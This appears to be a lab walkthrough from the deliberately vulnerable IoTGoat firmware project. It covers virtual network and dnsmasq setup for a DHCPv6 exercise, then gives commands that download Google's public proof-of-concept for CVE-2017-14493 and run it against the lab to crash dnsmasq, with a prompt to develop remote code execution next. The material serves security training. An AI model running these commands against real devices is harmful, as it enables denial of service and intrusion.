## The environment 

IoTGoat’s virtual machine is connected to the Host via a NAT network by default, illustrated in the image below. The Host Machine provides an IP address via DHCP to IoTGoat. Thus, the network connection including internet access to the VM is provided by the Host Machine. 

![alt_text](https://github.com/scriptingxss/IoTGoat/blob/Develop/images/IoTGoat-Dnsmasq0.png "IoTGoat Default Configuration")

To perform dnsmasq memory corruption attacks, we will exploit the DHCPv6 service of dnsmasq demonstrated in CVE-2017-14493. This requires the DHCPv6 service to be enabled within IoTGoat which will be used to distribute IP addresses in this exercise.  

To do so, a custom subnet (network) simulating a LAN behind IoTGoat will need to be configured. IoTGoat will serve the vulnerable dnsmasq DHCP service and give out IP addresses to VMs connected to the custom network, similar to how a normal router would behave. The following image shows the IoTGoat setup to the left with two hosts that are receiving IP addresses on the same virtual network while the right side provides a typical home internet environment. 

![alt_text](https://github.com/scriptingxss/IoTGoat/blob/Develop/images/IoTGoat-Dnsmasq1.png "IoTGoat in router configuration VS Home router configuration")


A typical home router is connected to the internet via an ISP (Internet Service Provider) on it’s WAN interface. Similarly, the Host Machine will also act as the ISP for IoTGoat as it provides internet to it’s WAN interface. Devices within the virtual network can access IoTGoat via the default IP address of 192.168.99.1 or IPv6 address - fdca:1:2:3:4::1234. Subsequent sections will provide walkthroughs for preparing the virtual network and IoTGoat configurations.


## Host setup (Create a custom subnet)


1. Create a custom network.
2. Add 2 Network adapters to IoTGoat.

In your virtualization software (VMWare, Virtualbox, etc.), create a custom network that can be used by IoTGoat as its LAN interface. The network should have the following specifications:



1. Disable DHCP for this subnet (IoTGoat will provide DHCP services).
2. Enable VMs on the network to connect to external networks (allows access to the internet)
3. Disallow connecting the host to the virtual network 

See the following links and associated images for further assistance with configuring such settings on popular virtualization platforms.


### VMWare Fusion

1. VMWare Fusion (top left)   ****                                                                                                                                                                                                                                                                                                      
2. Select Preferences
3. Select Network 
4. Click the 🔒button and authenticate to make changes
5. Click “+” sign to add a net virtual network interface 
6. Check the “Allow virtual machines on this network to connect to external networks (Using NAT) box

![alt_text](https://github.com/scriptingxss/IoTGoat/blob/Develop/images/IoTGoat-Dnsmasq2.png "image_tooltip")


Reference: [Creating Custom Networks](https://pubs.vmware.com/fusion-5/index.jsp?topic=%2Fcom.vmware.fusion.help.doc%2FGUID-C5837B81-9509-4F1B-9572-0EC0CFA87563.html )


### VMWare Workstation

![alt_text](https://github.com/scriptingxss/IoTGoat/blob/Develop/images/IoTGoat-Dnsmasq3.png "image_tooltip")


Reference: [Add a Host-Only Virtual Network](https://docs.vmware.com/en/VMware-Workstation-Pro/12.0/com.vmware.ws.using.doc/GUID-E08995A9-7DE6-4D92-8C6F-4F737C3A8AB3.html)


### VirtualBox 

![alt_text](https://github.com/scriptingxss/IoTGoat/blob/Develop/images/IoTGoat-Dnsmasq4.png "image_tooltip")


Reference:[How to create multiple NAT Networks in VirtualBox](https://www.techrepublic.com/article/how-to-create-multiple-nat-networks-in-virtualbox/) 


## Attacker setup

Use another virtual machine to communicate to the same IoTGoat virtual network interface configured in the previous section. The attacker computer should use the new virtual interface, vmnet3 used in the example shown below.

![alt_text](https://github.com/scriptingxss/IoTGoat/blob/Develop/images/IoTGoat-Dnsmasq5.png "Custom virtual network adapter")


The attacker computer should receive an IPv4 and IPv6 address from IoTGoat as highlighted in the following image.



![alt_text](https://github.com/scriptingxss/IoTGoat/blob/Develop/images/IoTGoat-Dnsmasq6.png "IPv4 & IPv6 addresses")
 

## IoTGoat setup

Two Network adapters must be created within the IoTGoat virtual machine (Select the “Add Device” and choose the “Network Adapter” device to add). 

The first network adapter is supposed to be connected to the custom network that we created (vmnet3 in the image above). 

The second network adapter must be connected to the Host VM via NAT. 

![alt_text](https://github.com/scriptingxss/IoTGoat/blob/Develop/images/IoTGoat-Dnsmasq7.png "Two IoTGoat adapters")


Now, network configurations on the IoTGoat host must be made. Specifically, static IPs and dnsmasq settings will need to be configured to serve IPv4 and IPv6 addresses in subnets via DHCP. 

A Dnsmasq setup script is available for performing the above changes. The script can be executed from the root folder, with examples provided below. To revert back to the original settings, execute the script with the “-d default” flag.


```
root@IoTGoat:/# ./dnsmasq_setup.sh 
#############
Please ensure Dnsmasq network setup has been followed. See https://tinyurl.com/dnsmasq
To set back to default, use -d default 
Usage: sh ./dnsmasq_setup.sh

#############
wl0(mac80211): Interface type not supported
Command failed: Not found
Command failed: Not found
wl0(mac80211): Interface type not supported

 [+] Done! 

root@IoTGoat:/# ./dnsmasq_setup.sh -d default
#############
Please ensure Dnsmasq network setup has been followed. See https://tinyurl.com/dnsmasq
To set back to default, use -d default 
Usage: sh ./dnsmasq_setup.sh

#############
Setting network configs back to default

 [+] Done! 
```

## Launching the attack

Attack instructions are noted in Google’s security research PoCs repository [https://github.com/google/security-research-pocs/blob/master/vulnerabilities/dnsmasq/CVE-2017-14493-instructions.txt](https://github.com/google/security-research-pocs/blob/master/vulnerabilities/dnsmasq/CVE-2017-14493-instructions.txt). For simplicity, download the raw python script for CVE-2017-14493 via wget and execute the payload targeting IoTGoat's statically configured IPv6 address at port 547 as shown below. 


```
$ wget https://raw.githubusercontent.com/google/security-research-pocs/master/vulnerabilities/dnsmasq/CVE-2017-14493.py

$ python CVE-2017-14493.py fdca:1:2:3:4::1234 547
[+] sending 120 bytes to fdca:1:2:3:4::1234:547
```

The following image shows the crash behavior from IoTGoat. 

![alt_text](https://github.com/scriptingxss/IoTGoat/blob/Develop/images/IoTGoat-Dnsmasq9.png "Dnsmasq crash")


With CVE-14493 vulnerability successfully verified, proceed with developing a working exploit to gain remote code execution. 